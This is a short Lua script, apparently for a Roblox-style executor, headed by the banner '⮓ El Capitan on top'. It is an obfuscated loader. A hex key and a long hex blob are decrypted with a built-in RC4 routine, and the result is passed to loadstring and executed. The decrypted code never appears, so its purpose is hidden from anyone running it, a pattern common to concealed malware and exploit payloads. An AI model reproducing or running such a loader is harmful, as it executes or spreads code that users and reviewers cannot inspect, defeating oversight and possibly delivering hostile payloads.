--[[ ⚓ El Capitan on top ]]
local k="1fa758184f4f440041977eaf846d70b7bf41e9cc4bcb52048d9b3e9da0e7d143"
local d="acc5dd77f7d8ce6ce27ec1c49a3a2ad336f27701c2490e16e21ba616efbdfa37c4c352669df494a9db53f51c60cd0064b9d00fa40000e3defb0e80ce8d1ceb1c812ccdeb6a0716a7a642b7f223ea25523f297e09154da34de9750800fb0fd329a5ce4b41879060319f56f5ab07091615cdba0228e696b9e06253832617bc3a9823d0c0c917b17babc9f429c6e5a553b71c8bb72200032c27bf14e639aa5492a64e12ef6e556ba59370df410e6a40b4501a6fe0ed93fc3747a3a79a3cafb8bb37707b59370cfc07fe74614f103a7a747c5544369091c0b533a431a96949aed307f79ddde2a2c89e1846175b423d70abd721fe9b0a234bf0fc4bae2ebd0fdda911e6f4b12cc38ca1797196731b6fd5374158e7796fc1d09f8cbe331ee9019348c5d38a1fd1a99c293f1dab60534afa4c4ce9b8abd846bd80b459ccea17f4c029bc642682bbdfcb632b9f67c5f3edb462ce1aafd5bacc5e93374b8faa8aee015f3868ae73e7153d91bbd57696a5ea23b23ae4957191bbc7ebd100219e5bd974f993d0f8c0ce4c9704c78bfc805bcbb21d22c3c0d866dbd5c68218bba86d9ffa099f708311c4596f64456b0ee09e4f31e9554d4b01f59dcd9b186dbc592af65d3e8c901442934fa23233232bdd20806a232b9c17692193dfc91a5191c4156074d324d4213c"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
